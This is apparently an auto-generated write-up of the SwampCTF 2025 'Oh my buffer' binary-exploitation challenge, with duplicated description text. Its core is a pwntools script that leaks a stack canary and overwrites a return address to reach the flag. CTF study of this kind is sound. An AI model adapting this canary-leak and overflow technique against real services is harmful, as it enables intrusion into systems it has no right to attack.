# Oh my buffer

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-20A9FA7A948F7F29`
> Repository: ufsit/SwampCTF-2025-Challenges
> Original path: pwn/Oh my buffer/README.md
> Source: https://github.com/ufsit/SwampCTF-2025-Challenges/blob/c279baf433ddc9ebf417d5e086603aceba5b19b7/pwn/Oh%20my%20buffer/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `buffer_overflow`
**Platform:** SwampCTF 2025 Challenges
**Difficulty:** 

## Description

The main idea behind the "Oh my buffer" challenge is to use the stdout buffer to hold the flag and force the user to force a flush with a small attack surface. In addition, the program was forked after printing the flag to stdout in order to obscure the win vector.

## Concept

The main idea behind the "Oh my buffer" challenge is to use the stdout buffer to hold the flag and force the user to force a flush with a small attack surface. In addition, the program was forked after printing the flag to stdout in order to obscure the win vector.

## Objective

Reproduce the documented solution for Oh my buffer and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1

## Tools

python, pwntools

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

```python
#!/usr/bin/env python3

from pwn import *

context.binary = elf = ELF("./binary.out")
io = connect("chals.swampctf.com", 40005)

io.sendlineafter(b"> ", b"2")
io.sendlineafter(b": ", b"32")
io.sendafter(b": ", b"A")

io.recvuntil(b": ")
io.recvn(24)

canary = u64(io.recvn(8))
log.success(f"Found canary: <REDACTED_FLAG>")

io.sendlineafter(b"> ", b"1")
io.sendlineafter(b": ", b"a")

payload = flat({24: canary, 40: p16(0x1469)})

io.sendafter(b": ", payload)
io.interactive()
```

## Source

- Repository: `ufsit/SwampCTF-2025-Challenges`
- Path: `pwn/Oh my buffer/README.md`
- Commit: `c279baf433ddc9ebf417d5e086603aceba5b19b7`
- URL: https://github.com/ufsit/SwampCTF-2025-Challenges/blob/c279baf433ddc9ebf417d5e086603aceba5b19b7/pwn/Oh%20my%20buffer/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
